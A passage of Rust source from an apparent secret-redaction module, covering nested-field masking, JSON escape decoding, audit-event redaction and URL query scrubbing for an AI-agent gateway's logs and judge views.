/// text as master does ([`kept_spans`]).
struct Protected(Vec<std::ops::Range<usize>>);

impl Protected {
    /// `spans` merged into disjoint ranges in order.
    fn merged(mut spans: Vec<std::ops::Range<usize>>) -> Self {
        spans.sort_by_key(|span| span.start);
        let mut merged: Vec<std::ops::Range<usize>> = Vec::new();
        for span in spans {
            match merged.last_mut() {
                Some(last) if span.start < last.end => last.end = last.end.max(span.end),
                _ => merged.push(span),
            }
        }
        Self(merged)
    }

    /// Whether `token` lies inside one of the ranges.
    fn contains(&self, token: &std::ops::Range<usize>) -> bool {
        let at = self.0.partition_point(|range| range.start <= token.start);
        at > 0 && token.end <= self.0[at - 1].end
    }
}

/// The decoded escape depth of a quote after a run of `run` backslashes: an
/// even run (none, or escaped backslashes) leaves it the text's own quote,
/// depth 0; an odd run escapes it, one level deeper than the quote the run
/// decodes to (`(run - 1) / 2` backslashes before it). So `\"` and `\\\\\"`
/// (a key ending in a data backslash, Quill #19950) are both depth 1.
fn escape_depth(mut run: usize) -> usize {
    let mut depth = 0;
    while run % 2 == 1 {
        depth += 1;
        run = (run - 1) / 2;
    }
    depth
}

/// Where property names may stand in a text as written (Quill #19926): the
/// bytes between two quotes of one kind where the later quote is followed by
/// optional White_Space and `:` (the quoted-name form's `\s*:`), as a JSON or
/// YAML key is. Read on the whole text, whatever the field forms make of it:
/// a key the quoted-name form cannot read (`"a=b launch_code=x c": 1`) is
/// still a key.
///
/// A quote's kind is its character and its decoded escape depth
/// ([`escape_depth`]), so a document embedded in a string (`\"name\": 1`) has
/// its names read too, however a name's own backslashes are escaped. The span
/// starts after the nearest earlier quote of the same kind, which is a name's
/// own opening quote whenever the name holds no quote of its kind. That later
/// quote may itself open a string (`'x' launch_code=tok ':8080'`): the span
/// between is then no name, and the overlay leaves it as master does. It errs
/// that way, never towards rewriting a name.
fn property_name_spans(text: &str) -> Vec<std::ops::Range<usize>> {
    let mut previous: std::collections::HashMap<(char, usize), usize> =
        std::collections::HashMap::new();
    let mut spans = Vec::new();
    let mut backslashes = 0;
    for (at, c) in text.char_indices() {
        if c == '\\' {
            backslashes += 1;
            continue;
        }
        let run = std::mem::take(&mut backslashes);
        if !matches!(c, '"' | '\'') {
            continue;
        }
        if let Some(open) = previous.insert((c, escape_depth(run)), at)
            && text[at + 1..].trim_start().starts_with(':')
        {
            spans.push(open + 1..at);
        }
    }
    spans
}

/// The character a JSON string escape at `at` (a backslash) stands for, and
/// the escape's length in bytes; `None` when no JSON escape starts there. A
/// lone surrogate reads as U+FFFD.
fn json_escape(raw: &str, at: usize) -> Option<(char, usize)> {
    let rest = &raw[at + 1..];
    let unit = |hex: &str| {
        hex.get(..4)
            .filter(|digits| digits.bytes().all(|byte| byte.is_ascii_hexdigit()))
            .and_then(|digits| u32::from_str_radix(digits, 16).ok())
    };
    let simple = match rest.chars().next()? {
        '"' => '"',
        '\\' => '\\',
        '/' => '/',
        'b' => '\u{8}',
        'f' => '\u{c}',
        'n' => '\n',
        'r' => '\r',
        't' => '\t',
        'u' => {
            let high = unit(&rest[1..])?;
            if let Some(c) = char::from_u32(high) {
                return Some((c, 6));
            }
            if (0xD800..0xDC00).contains(&high)
                && rest[5..].starts_with("\\u")
                && let Some(low) = unit(&rest[7..]).filter(|low| (0xDC00..0xE000).contains(low))
                && let Some(c) = char::from_u32(0x10000 + ((high - 0xD800) << 10) + (low - 0xDC00))
            {
                return Some((c, 12));
            }
            return Some(('\u{FFFD}', 6));
        }
        _ => return None,
    };
    Some((simple, 2))
}

/// The characters of a JSON string's inner bytes `raw`, read leniently: a
/// backslash that starts no JSON escape stands for itself. `raw_at[i]` is the
/// offset in `raw` of the escape or character that byte `i` of `text` comes
/// from, and `raw_at[text.len()]` is `raw.len()`, so a range of `text` maps to
/// the raw bytes that write it.
struct Decoded {
    text: String,
    raw_at: Vec<usize>,
}

impl Decoded {
    fn of(raw: &str) -> Self {
        let mut text = String::with_capacity(raw.len());
        let mut raw_at = Vec::with_capacity(raw.len() + 1);
        let mut at = 0;
        while at < raw.len() {
            let (c, len) = match raw[at..].starts_with('\\').then(|| json_escape(raw, at)) {
                Some(Some(escape)) => escape,
                _ => {
                    let c = raw[at..].chars().next().expect("at is below raw.len()");
                    (c, c.len_utf8())
                }
            };
            raw_at.extend(std::iter::repeat_n(at, c.len_utf8()));
            text.push(c);
            at += len;
        }
        raw_at.push(raw.len());
        Self { text, raw_at }
    }

    /// The raw bytes that write `span` of the decoded text, at `offset`.
    fn raw_span(&self, span: std::ops::Range<usize>, offset: usize) -> std::ops::Range<usize> {
        offset + self.raw_at[span.start]..offset + self.raw_at[span.end]
    }
}

/// How many levels of string escaping [`kept_spans`] decodes. A part still
/// escaped below them is kept as master shows it, as a document is.
const DECODE_LEVELS: usize = 8;

/// The spans of `text` the overlay leaves as master shows them (Quill #19926,
/// #19950; Vellum #19952): `(names, documents)`.
///
/// - **Names:** where property names may stand as written
///   ([`property_name_spans`]), and, in each part of the text between its
///   unescaped double quotes (the part before the first and after the last
///   too), where they stand once that part is decoded as a JSON string's text
///   ([`Decoded`]), level by level. A name written with `\u0022` or `\u0027`,
///   or in a document the cut leaves open, is read so; only the name is kept,
///   never a value beside it.
/// - **Documents:** each part between two unescaped double quotes whose
///   decoded text parses as JSON ([`parses_as_embedded_json`]) is kept whole,
///   as [`redact_json`] keeps embedded JSON on master's path (Vellum #19911),
///   at every decoded level too; and a part still escaped after
///   [`DECODE_LEVELS`] levels.
fn kept_spans(
    text: &str,
    level: usize,
) -> (Vec<std::ops::Range<usize>>, Vec<std::ops::Range<usize>>) {
    let mut names = property_name_spans(text);
    let mut documents = Vec::new();
    let mut quotes = Vec::new();
    let mut backslashes = 0;
    for (at, c) in text.char_indices() {
        if c == '\\' {
            backslashes += 1;
            continue;
        }
        let run = std::mem::take(&mut backslashes);
        if c == '"' && run % 2 == 0 {
            quotes.push(at);
        }
    }
    let starts = std::iter::once(0).chain(quotes.iter().map(|quote| quote + 1));
    let ends = quotes.iter().copied().chain(std::iter::once(text.len()));
    for (index, (start, end)) in starts.zip(ends).enumerate() {
        let whole = index > 0 && index <= quotes.len().saturating_sub(1);
        let raw = &text[start..end];
        if !raw.contains('\\') {
            if whole && parses_as_embedded_json(raw) {
                documents.push(start..end);
            }
            continue;
        }
        let decoded = Decoded::of(raw);
        if whole && parses_as_embedded_json(&decoded.text) {
            documents.push(start..end);
        } else if decoded.text != raw {
            if level + 1 >= DECODE_LEVELS {
                documents.push(start..end);
                continue;
            }
            let (inner_names, inner_documents) = kept_spans(&decoded.text, level + 1);
            names.extend(
                inner_names
                    .into_iter()
                    .map(|span| decoded.raw_span(span, start)),
            );
            documents.extend(
                inner_documents
                    .into_iter()
                    .map(|span| decoded.raw_span(span, start)),
            );
        }
    }
    (names, documents)
}

/// The nested overlay's decision for each sensitive field of `text` (Sieve
/// #19707 round 4, token-only; Vellum #19897, #19905; Quill #19917).
///
/// The three forms' fields are all read on `text` as it stands, one revision,
/// at any depth ([`form_fields`]); a field two forms read with the same span is
/// one field. A sensitive field is masked only when:
/// - its value, or a quoted value's inner text, is one token ([`is_token`]),
///   not starting with `--` and not followed by optional white space and `=`
///   or `:` (it would be a name);
/// - the value ends a word: after a bare value's last byte, or after a
///   quoted value's closing quote, comes the text's end, White_Space, `,`,
///   `}`, `]`, or an enclosing quoted value's own closing quote (`don't`,
///   `a|b`, `ab'`, `xx-<redacted>` and `'ab'cd` are skipped whole, never
///   masked in part);
/// - its token lies where no property name may stand, and inside no
///   document embedded in a string ([`kept_spans`]);
/// - against every other field around it (at most [`NESTED_OWNER_LIMIT`]
///   containing or crossing its start, counted exactly), its whole span lies
///   inside that field's inner text or apart from that field's span: any
///   partial overlap skips it (Quill #19895: no clipping, no carve-out), and
///   so does any field starting inside its span;
/// - it lies inside some other field's inner text (a top-level field is
///   master's).
///
/// The mask covers the token only: a quoted value keeps its quotes. A token
/// holds no quote, separator or operator, so a mask never crosses another
/// value's end, and Mask and Keep write the same `<redacted>`.
fn nested_decisions(text: &str, context: &RedactionContext) -> Vec<NestedDecision> {
    let mut owners: Vec<NestedField> = NESTED
        .iter()
        .flat_map(|(name_pattern, form)| form_fields(text, name_pattern, *form))
        .collect();
    owners.sort_by_key(|field| (field.name.start, std::cmp::Reverse(field.value.end)));
    owners.dedup_by(|later, earlier| later.span() == earlier.span());
    let (names, documents) = kept_spans(text, 0);
    let (names, documents) = (Protected::merged(names), Protected::merged(documents));
    // Where a quoted value's inner text ends: that value's own closing quote.
    let quoted_ends: std::collections::HashSet<usize> = owners
        .iter()
        .filter(|field| field.quoted)
        .map(|field| field.inner.end)
        .collect();
    let mut decisions = Vec::new();
    // The sweep: `active` holds exactly the fields that start at or before
    // the candidate's start and end after it (owners enter in start order and
    // leave by end); a field starting inside the candidate's span is the next
    // one in start order (`owners[entered]`).
    let mut active: std::collections::BinaryHeap<std::cmp::Reverse<(usize, usize)>> =
        std::collections::BinaryHeap::new();
    let mut entered = 0;
    for (at, field) in owners.iter().enumerate() {
        let key = text[field.name.clone()].trim_start_matches('-');
        if !is_sensitive_key(key, context) {
            continue;
        }
        let span = field.span();
        while entered < owners.len() && owners[entered].name.start <= span.start {
            active.push(std::cmp::Reverse((owners[entered].value.end, entered)));
            entered += 1;
        }
        while active
            .peek()
            .is_some_and(|std::cmp::Reverse((end, _))| *end <= span.start)
        {
            active.pop();
        }
        let token = if field.quoted {
            field.inner.clone()
        } else {
            field.value.clone()
        };
        let after = if field.quoted {
            field.value.end
        } else {
            token.end
        };
        let ends_word = after == text.len()
            || text[after..]
                .starts_with(|c: char| c.is_whitespace() || matches!(c, ',' | '}' | ']'))
            || quoted_ends.contains(&after);
        let outcome = if !is_token(&text[token.clone()]) {
            Err(NestedSkip::NotToken)
        } else if !ends_word {
            Err(NestedSkip::WordContinues)
        } else if text[token.clone()].starts_with("--") {
            Err(NestedSkip::LongArgumentName)
        } else if text[field.value.end..].trim_start().starts_with(['=', ':']) {
            Err(NestedSkip::AssignmentName)
        } else if names.contains(&token) {
            Err(NestedSkip::PropertyName)
        } else if documents.contains(&token) {
            Err(NestedSkip::EmbeddedDocument)
        } else if active.len() > NESTED_OWNER_LIMIT + 1 {
            Err(NestedSkip::TooManyOwners)
        } else {
            // Every field around its start contains it in its inner text or
            // crosses it; in owner order, so the decision names the first.
            let mut around: Vec<usize> = active
                .iter()
                .map(|std::cmp::Reverse((_, other))| *other)
                .filter(|other| *other != at)
                .collect();
            around.sort_unstable();
            let mut nested = false;
            let mut overlap = None;
            for other in around {
                let owner = &owners[other];
                if owner.inner.start <= span.start && span.end <= owner.inner.end {
                    nested = true;
                } else {
                    overlap = Some(owner.span());
                    break;
                }
            }
            if overlap.is_none() {
                overlap = owners
                    .get(entered)
                    .filter(|owner| owner.name.start < span.end)
                    .map(NestedField::span);
            }
            match (overlap, nested) {
                (Some(owner), _) => Err(NestedSkip::Overlap(owner)),
                (None, false) => Err(NestedSkip::NotNested),
                (None, true) => Ok(token),
            }
        };
        decisions.push(NestedDecision {
            field: field.clone(),
            outcome,
        });
    }
    decisions
}

/// The nested field overlay (Sieve #19707 round 4): `text` with the value of
/// each sensitive field nested inside another field's value masked, where that
/// value is one token ([`nested_decisions`]). It only replaces tokens of its
/// input with `<redacted>`, so whatever its input masks stays masked. Callers
/// run it last, on a path's final text: [`redact_text_with_keys`],
/// [`redact_file_text_with_keys`], each plain string value of [`redact_json`],
/// and the judge's conversation and file text after its DLP and secret-named
/// passes. With no keys it returns `text` unchanged, as master's field rules do.
pub fn nested_field_overlay(text: &str, keys: &[String]) -> String {
    overlay_with_context(text, &RedactionContext::new(keys), text.len(), false)
}

/// Judge-surface variant of [`nested_field_overlay`] that preserves unquoted
/// zero-argument code calls (`collections.Counter()`, `Vec::new()`) so the
/// Safety Judge is not blinded on code variables whose names include `token`.
pub fn nested_field_overlay_for_judge(text: &str, keys: &[String]) -> String {
    overlay_with_context(text, &RedactionContext::new(keys), text.len(), true)
}

/// [`nested_field_overlay`] decided on all of `text`, written for its first
/// `keep` bytes only, for a caller that shows a cut text (Quill #19926,
/// Vellum #19932): every byte of `text[..keep]` outside an accepted token is
/// copied as it stands, so the overlay moves no cut, and a token the cut runs
/// through is masked up to the cut. `keep` is clamped safely to a valid UTF-8
/// character boundary via `floor_char_boundary` (BUG-014-15).
pub fn nested_field_overlay_prefix(text: &str, keys: &[String], keep: usize) -> String {
    let keep = text.floor_char_boundary(keep.min(text.len()));
    overlay_with_context(text, &RedactionContext::new(keys), keep, false)
}

/// Judge-surface prefix variant of [`nested_field_overlay_prefix`].
pub fn nested_field_overlay_prefix_for_judge(text: &str, keys: &[String], keep: usize) -> String {
    let keep = text.floor_char_boundary(keep.min(text.len()));
    overlay_with_context(text, &RedactionContext::new(keys), keep, true)
}

fn overlay_with_context(
    text: &str,
    context: &RedactionContext,
    keep: usize,
    keep_code_calls: bool,
) -> String {
    if !context.configured_keys_active || !has_field_syntax(text) {
        return text[..keep].to_owned();
    }
    let mut out = String::with_capacity(keep);
    let mut copied = 0;
    for decision in nested_decisions(text, context) {
        let token = match decision.outcome {
            Ok(token) => {
                if keep_code_calls
                    && !decision.field.quoted
                    && crate::judge_mask::is_code_expression_rhs(
                        &text[token.clone()],
                        &text[token.end..],
                    )
                {
                    continue;
                }
                token
            }
            // Fail closed at NESTED_OWNER_LIMIT (R13-A-2): mask the candidate
            // token instead of silently leaking a configured secret.
            Err(NestedSkip::TooManyOwners) => {
                if decision.field.quoted {
                    decision.field.inner.clone()
                } else {
                    decision.field.value.clone()
                }
            }
            Err(_) => continue,
        };
        if token.start >= keep {
            continue;
        }
        if token.start < copied {
            if token.end > copied {
                out.push_str(MASK);
                copied = token.end.min(keep);
            }
            continue;
        }
        out.push_str(&text[copied..token.start]);
        out.push_str(MASK);
        copied = token.end.min(keep);
    }
    out.push_str(&text[copied..keep]);
    out
}

/// Whether [`embedded_json_step`] reads `text` as JSON: its own test.
fn parses_as_embedded_json(text: &str) -> bool {
    let trimmed = text.trim();
    (trimmed.starts_with('{') || trimmed.starts_with('[') || trimmed.starts_with('"'))
        && serde_json::from_str::<Value>(trimmed).is_ok()
}

/// Per-scan redactor for streams of records with repeated field names.
/// It never retains values, rewritten keys, or references to a previous row.
/// A new instance is required for each configuration.
pub struct JsonBatchRedactor {
    context: RedactionContext,
    fields: FieldDecisions,
}

const MAX_BATCH_FIELDS: usize = 256;
const MAX_BATCH_NAME_BYTES: usize = 96;
type FieldDecisions =
    std::cell::RefCell<std::collections::HashMap<String, (quoted_fields::ValueKind, bool)>>;

impl JsonBatchRedactor {
    pub fn new(configured_keys: &[String]) -> Self {
        Self {
            context: RedactionContext::new(configured_keys),
            fields: FieldDecisions::default(),
        }
    }

    pub fn redact(&self, value: &Value) -> Value {
        let mut bounds = NestedSplitBounds::default();
        let nested_spans = collect_nested_leaf_splits(value, &self.context, None, &mut bounds);
        if bounds.requires_whole_value_mask() {
            return Value::String(MASK.into());
        }
        redact_node(
            value,
            &self.context,
            0,
            0,
            true,
            None,
            Some(&self.fields),
            &nested_spans,
        )
    }
}

pub fn redact_json(value: &Value, configured_keys: &[String]) -> Value {
    let context = RedactionContext::new(configured_keys);
    redact_value_with(value, &context, 0, 0, true, None)
}

/// Zero-Leak JSON redaction combining canonical secret rules, `configured_keys`,
/// and `DlpEngine` (`Secret` + optional `Pii` extras) inside every decoded
/// nested JSON string (BUG-014-09).
pub fn redact_json_with_dlp(
    value: &Value,
    configured_keys: &[String],
    dlp: &crate::dlp::DlpEngine,
    include_pii: bool,
) -> Value {
    let context = RedactionContext::new(configured_keys);
    redact_value_with(value, &context, 0, 0, true, Some((dlp, include_pii)))
}

/// Zero-Leak text redaction combining canonical secret rules, `configured_keys`,
/// nested field overlay, and `DlpEngine` (`Secret` + optional `Pii` extras).
pub fn redact_text_with_keys_and_dlp(
    input: &str,
    keys: &[String],
    dlp: &crate::dlp::DlpEngine,
    include_pii: bool,
) -> String {
    let context = RedactionContext::new(keys);
    let base = redact_text_with_context(input, &context, Some((dlp, include_pii)));
    overlay_with_context(&base, &context, base.len(), false)
}

static DEFAULT_EFFECTIVE_REDACT_KEYS: LazyLock<Vec<String>> = LazyLock::new(|| {
    let mut keys = Vec::with_capacity(crate::audit_index::LOGS_DEFAULT_REDACT_KEYS.len());
    for key in crate::audit_index::LOGS_DEFAULT_REDACT_KEYS {
        if !keys
            .iter()
            .any(|existing: &String| existing.eq_ignore_ascii_case(key))
        {
            keys.push(key.to_owned());
        }
    }
    keys
});

/// Cached built-in Logs and Replay redaction keys used when no custom keys are configured.
pub fn default_effective_redact_keys() -> &'static [String] {
    &DEFAULT_EFFECTIVE_REDACT_KEYS
}

/// Returns [`default_effective_redact_keys`] borrowed when `configured` is empty,
/// avoiding per-call `Vec<String>` and element `String` allocations on the default path.
pub fn effective_redact_keys_cow(configured: &[String]) -> Cow<'static, [String]> {
    if configured.is_empty() {
        return Cow::Borrowed(default_effective_redact_keys());
    }
    Cow::Owned(effective_redact_keys(configured))
}

/// The configured keys plus the built-in Logs and Replay names ([`crate::audit_index::LOGS_DEFAULT_REDACT_KEYS`]):
/// the one key list a Session Replay capture is stored with and every dashboard view redacts with (Sieve #19725),
/// so a value the page masks never reaches disk raw. Never empty, so the text field rules always run.
pub fn effective_redact_keys(configured: &[String]) -> Vec<String> {
    if configured.is_empty() {
        return DEFAULT_EFFECTIVE_REDACT_KEYS.clone();
    }
    let mut keys = Vec::with_capacity(configured.len() + DEFAULT_EFFECTIVE_REDACT_KEYS.len());
    keys.extend(configured.iter().cloned());
    for key in DEFAULT_EFFECTIVE_REDACT_KEYS.iter() {
        if !keys
            .iter()
            .any(|existing| existing.eq_ignore_ascii_case(key))
        {
            keys.push(key.clone());
        }
    }
    keys
}

/// Project a copy for disk, memory/SSE, metrics and drains without modifying
/// executable tool arguments or typed IDs/counters needed by audit consumers.
/// Applies `redact_text_with_keys(..., keys)` uniformly across ALL text fields,
/// including `client_identity.{terminal_name, client_version, client_os,
/// client_os_source}` (BUG-014-11).
pub fn redact_audit_event(
    event: &crate::types::AuditEvent,
    keys: &[String],
) -> crate::types::AuditEvent {
    let mut event = event.clone();
    event.tool_args_redacted = redact_json(&event.tool_args_redacted, keys);
    for text in [
        &mut event.session_id,
        &mut event.provider,
        &mut event.model,
        &mut event.tool_name,
        &mut event.heuristic_result,
        &mut event.final_action,
        &mut event.wire_format,
        &mut event.upstream_provider_name,
        &mut event.upstream_provider_endpoint,
        &mut event.upstream_model,
        &mut event.route_model,
        &mut event.route_canonical,
        &mut event.decision_source,
        &mut event.node_id,
    ] {
        *text = redact_text_with_keys(text, keys);
    }
    for text in [
        &mut event.judge_result,
        &mut event.chain_result,
        &mut event.judge_reasoning,
        &mut event.judge_provider_name,
        &mut event.judge_model,
        &mut event.judge_endpoint,
        &mut event.judge_routing_reason,
        &mut event.judge_skip_reason,
        &mut event.allocation_id,
        &mut event.judge_prompt_digest,
        &mut event.judge_verdict_source,
    ]
    .into_iter()
    .flatten()
    {
        *text = redact_text_with_keys(text, keys);
    }
    if let Some(reason) = &mut event.allocation_displaced_flag_reason {
        *reason = redact_text_with_keys(reason, keys);
    }
    for texts in [&mut event.judge_concerns, &mut event.judge_suggestions]
        .into_iter()
        .flatten()
    {
        for text in texts {
            *text = redact_text_with_keys(text, keys);
        }
    }
    if let Some(observation) = event.judge_observation.as_mut() {
        for provider in observation
            .requests
            .iter_mut()
            .map(|request| &mut request.provider)
            .chain(observation.selected_provider.iter_mut())
        {
            provider.name = redact_text_with_keys(&provider.name, keys);
            provider.model = redact_text_with_keys(&provider.model, keys);
            provider.endpoint_origin = redact_text_with_keys(&provider.endpoint_origin, keys);
        }
    }
    // A provider's error body was masked whole before it was cut (owner
    // request 3); masked again here with the row's keys, like every other text.
    for failure in &mut event.judge_provider_failures {
        failure.provider = redact_text_with_keys(&failure.provider, keys);
        failure.model = redact_text_with_keys(&failure.model, keys);
        if let Some(detail) = failure.detail.as_mut() {
            *detail = redact_text_with_keys(detail, keys);
        }
    }
    // Client-reported terminal identity is free text (paths, host, agent,
    // terminal_name, client_version, client_os, client_os_source — BUG-014-11).
    if let Some(identity) = event.client_identity.as_deref_mut() {
        identity.client = redact_text_with_keys(&identity.client, keys);
        for text in [
            &mut identity.client_version,
            &mut identity.cwd,
            &mut identity.agent_id,
            &mut identity.agent_type,
            &mut identity.host,
            &mut identity.project_dir,
            &mut identity.terminal_name,
            &mut identity.client_os,
            &mut identity.client_os_source,
        ]
        .into_iter()
        .flatten()
        {
            *text = redact_text_with_keys(text, keys);
        }
    }
    // Out-of-process extension annotations are untrusted free text and must
    // pass through the same redaction rules before storage or downstream sinks.
    for annotation in &mut event.extension_annotations {
        annotation.extension = redact_text_with_keys(&annotation.extension, keys);
        annotation.hook_point = redact_text_with_keys(&annotation.hook_point, keys);
        if let Some(verdict) = annotation.verdict.as_mut() {
            *verdict = redact_text_with_keys(verdict, keys);
        }
        if let Some(code) = annotation.code.as_mut() {
            *code = redact_text_with_keys(code, keys);
        }
        if let Some(rule_id) = annotation.rule_id.as_mut() {
            *rule_id = redact_text_with_keys(rule_id, keys);
        }
        if let Some(message) = annotation.message.as_mut() {
            *message = redact_text_with_keys(message, keys);
        }
        for tag in &mut annotation.tags {
            *tag = redact_text_with_keys(tag, keys);
        }
    }
    if let Some(ctx) = event.client_context.as_mut() {
        for text in [
            &mut ctx.terminal_id,
            &mut ctx.terminal_generation,
            &mut ctx.parent_session_id,
            &mut ctx.run_id,
            &mut ctx.agent_label,
            &mut ctx.tty_dev,
        ]
        .into_iter()
        .flatten()
        {
            *text = redact_text_with_keys(text, keys);
        }
    }
    for text in [
        &mut event.approval_actor_principal,
        &mut event.approval_actor_session_id,
        &mut event.approval_rationale,
        &mut event.forwarded_via_node_id,
    ]
    .into_iter()
    .flatten()
    {
        *text = redact_text_with_keys(text, keys);
    }
    if let Some(breakdown) = event.command_breakdown.as_mut() {
        breakdown.redact_with_keys(keys);
        const COMMAND_ARG_KEYS: &[&str] = &[
            "command", "cmd", "script", "shell", "bash", "sh", "argv", "args", "input", "code",
        ];
        let command_masked_in_args = event.tool_args_redacted.as_object().is_some_and(|obj| {
            obj.iter().any(|(k, v)| {
                COMMAND_ARG_KEYS
                    .iter()
                    .any(|candidate| k.eq_ignore_ascii_case(candidate))
                    && v.as_str() == Some(MASK)
            })
        });
        if command_masked_in_args {
            breakdown.mask_command_text();
        }
    }
    if let Some(pow) = event.proof_of_work.as_mut() {
        pow.guard_action = redact_text_with_keys(&pow.guard_action, keys);
        for trigger in &mut pow.triggers {
            *trigger = redact_text_with_keys(trigger, keys);
        }
        if let Some(verdict) = pow.judge_audit_verdict.as_mut() {
            *verdict = redact_text_with_keys(verdict, keys);
        }
        if let Some(summary) = pow.summary.as_mut() {
            *summary = redact_text_with_keys(summary, keys);
        }
    }
    // Approval bearer tokens authorize a live registry decision. They are
    // intentionally absent from every audit projection, including the
    // in-memory store and broadcasts consumed by dashboard/API handlers.
    event.approval_token = None;
    event
}

static URL_USERINFO_OR_QUERY_REGEX: LazyLock<regex::Regex> = LazyLock::new(|| {
    regex::Regex::new(
        r#"(?i)\b(https?|wss?|smtp|smtps)(://|:\\\\|:/\\|:\\/|:\\)([^/\\\s"'<>]+@)?([^\s"'<>/?#\\]+)(/[^\s"'<>?#]*)?(\?[^\s"'<>#]*)?(#[^\s"'<>]*)?"#,
    )
    .expect("valid URL scrub regex")
});

/// Mask URL userinfo (`://u:p@`, `:\u:p@`, `:\\u:p@`, `//u:p@`), query strings
/// (`?token=...`), and fragments, then run [`redact_text_with_keys`] with
/// effective keys so outbound alert notifications, uptime errors, and
/// projections never leak secrets.
pub fn redact_egress_text(input: &str, keys: &[String]) -> String {
    let scrubbed = URL_USERINFO_OR_QUERY_REGEX.replace_all(input, |caps: &regex::Captures<'_>| {
        let scheme = caps.get(1).map_or("", |m| m.as_str());
        let sep = caps.get(2).map_or("://", |m| m.as_str());
        let userinfo = if caps.get(3).is_some() {
            "<redacted>@"
        } else {
            ""
        };
        let host = caps.get(4).map_or("", |m| m.as_str());
        let path = caps.get(5).map_or("", |m| m.as_str());
        let query = if caps.get(6).is_some() {
            "?<redacted>"
        } else {
            ""
        };
        let fragment = if caps.get(7).is_some() {
            "#<redacted>"
        } else {
            ""
        };
        format!("{scheme}{sep}{userinfo}{host}{path}{query}{fragment}")
    });
    redact_text_with_keys(&scrubbed, keys)
}
fn is_sensitive_key(key: &str, context: &RedactionContext) -> bool {
    crate::secret_corpus::is_built_in_or_configured_sensitive_key(key, &context.configured_keys)
}

#[cfg(test)]
thread_local! {
    /// Exact applications of the embedded-JSON string step. Test-only; release builds compile it out.
    static EMBEDDED_JSON_STEPS: std::cell::Cell<usize> = const { std::cell::Cell::new(0) };
}

/// Normalize the only permitted difference between the string step and the raw pass: the
/// quoted-field pass unquotes an already-masked value, at any depth of JSON escaping (R3-names:
/// `"<redacted>"`, `\"<redacted>\"`, …), so compare with those quotes removed.
pub fn normalize_mask(text: &str) -> String {
    static QUOTED_MASK: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(r#"\\*["']<redacted>\\*["']"#).expect("static quoted mask expression")
    });
    QUOTED_MASK.replace_all(text, MASK).into_owned()
}

#[cfg(test)]
fn redact_value(
    value: &Value,
    context: &RedactionContext,
    depth: usize,
    embedded_depth: usize,
) -> Value {
    redact_value_with(value, context, depth, embedded_depth, false, None)
}

#[cfg(test)]
fn embedded_json_step(
    text: &str,
    context: &RedactionContext,
    depth: usize,
    embedded_depth: usize,
) -> String {
    match redact_value_with(
        &Value::String(text.to_owned()),
        context,
        depth,
        embedded_depth,
        false,
        None,
    ) {
        Value::String(s) => s,
        _ => MASK.into(),
    }
}

const MAX_NESTED_SPLIT_DEPTH: usize = 64;
const MAX_NESTED_SPLIT_LEAVES: usize = 512;

#[derive(Default)]
struct NestedSplitBounds {
    depth_exceeded: bool,
    leaves_exceeded: bool,
}

impl NestedSplitBounds {
    fn requires_whole_value_mask(&self) -> bool {
        match (self.depth_exceeded, self.leaves_exceeded) {
            // Depth excess whole-masks collected shallow leaves in the
            // collector and masks omitted deep subtrees in the walk; preserving
            // the root shape keeps the frozen deep-only reference unchanged.
            (false, false) | (true, false) => false,
            // A partial leaf set cannot prove that cross-leaf scans are complete.
            (_, true) => true,
        }
    }
}

fn is_plausible_cross_break_sk(name: &str, token: &str) -> bool {
    if name != "openai_api_key" {
        return true;
    }
    if !crate::secret_corpus::is_plausible_sk_token(token) {
        return false;
    }
    let lower = token.to_ascii_lowercase();
    if lower.starts_with("sk-proj-")
        || lower.starts_with("sk-ant-")
        || lower.starts_with("sk-svcacct-")
        || lower.starts_with("sk-live-")
        || lower.starts_with("sk-test-")
    {
        return true;
    }
    let body = &token[3..];
    let has_digit = body.bytes().any(|b| b.is_ascii_digit());
    let has_upper = body.bytes().any(|b| b.is_ascii_uppercase());
    let has_lower = body.bytes().any(|b| b.is_ascii_lowercase());
    has_digit || (has_upper && has_lower)
}

fn collect_json_string_leaves<'a>(
    value: &'a Value,
    context: &RedactionContext,
    depth: usize,
    out: &mut Vec<(usize, &'a str)>,
    bounds: &mut NestedSplitBounds,
) {
    if depth > MAX_NESTED_SPLIT_DEPTH {
        // The redaction walk masks this subtree. Keep scanning siblings so
        // shallow cross-leaf spans are not lost merely because a deep branch
        // exists elsewhere in the document.
        bounds.depth_exceeded = true;
        return;
    }
    if out.len() >= MAX_NESTED_SPLIT_LEAVES {
        // Never turn a partial leaf set into an apparently clean scan.
        bounds.leaves_exceeded = true;
        return;
    }
    match value {
        Value::String(s) => {
            if !s.is_empty() {
                out.push((std::ptr::from_ref(value).addr(), s.as_str()));
            }
        }
        Value::Array(items) => {
            for item in items {
                if out.len() >= MAX_NESTED_SPLIT_LEAVES {
                    bounds.leaves_exceeded = true;
                    break;
                }
                collect_json_string_leaves(item, context, depth + 1, out, bounds);
            }
        }
        Value::Object(map) => {
            let kv_pair_sensitive = object_has_sensitive_kv_pair(map, context);
            for (k, v) in map {
                if out.len() >= MAX_NESTED_SPLIT_LEAVES {
                    bounds.leaves_exceeded = true;
                    break;
                }
                let kind = quoted_fields::ValueKind::of(v);
                let folded = fold_confusables_str(k);
                let stripped = strip_obfuscation_and_fold_view(k);
                let already_masked = quoted_fields::masks_field(k, kind, context)
                    || (folded.as_ref() != k.as_str()
                        && quoted_fields::masks_field(folded.as_ref(), kind, context))
                    || (stripped.is_modified()
                        && quoted_fields::masks_field(stripped.as_str(), kind, context))
                    || (kv_pair_sensitive && is_generic_kv_value_key(k))
                    || (crate::secret_corpus::normalized_key(k) == "tokens"
                        && matches!(
                            kind,
                            quoted_fields::ValueKind::Text | quoted_fields::ValueKind::Container
                        ));
                if already_masked {
                    continue;
                }
                collect_json_string_leaves(v, context, depth + 1, out, bounds);
            }
        }
        Value::Null | Value::Bool(_) | Value::Number(_) => {}
    }
}

fn mark_nested_match(
    joined: &str,
    ranges: &[(usize, usize, usize, &str)],
    result: &mut std::collections::HashMap<usize, Vec<(usize, usize)>>,
    ms: usize,
    me: usize,
    matches_sub: Option<&dyn Fn(&str) -> bool>,
) {
    if ms >= me {
        return;
    }
    let overlapping: Vec<(usize, usize, usize, &str)> = ranges
        .iter()
        .copied()
        .filter(|&(cs, ce, _, _)| cs < me && ce > ms)
        .collect();
    if overlapping.len() < 2 {
        return;
    }
    let mut lo = 0usize;
    let mut hi = overlapping.len();
    if let Some(matches_sub) = matches_sub {
        let sub_matches = |lo: usize, hi: usize| -> bool {
            let s = ms.max(overlapping[lo].0);
            let e = me.min(overlapping[hi - 1].1);
            s < e
                && joined.is_char_boundary(s)
                && joined.is_char_boundary(e)
                && matches_sub(&joined[s..e])
        };
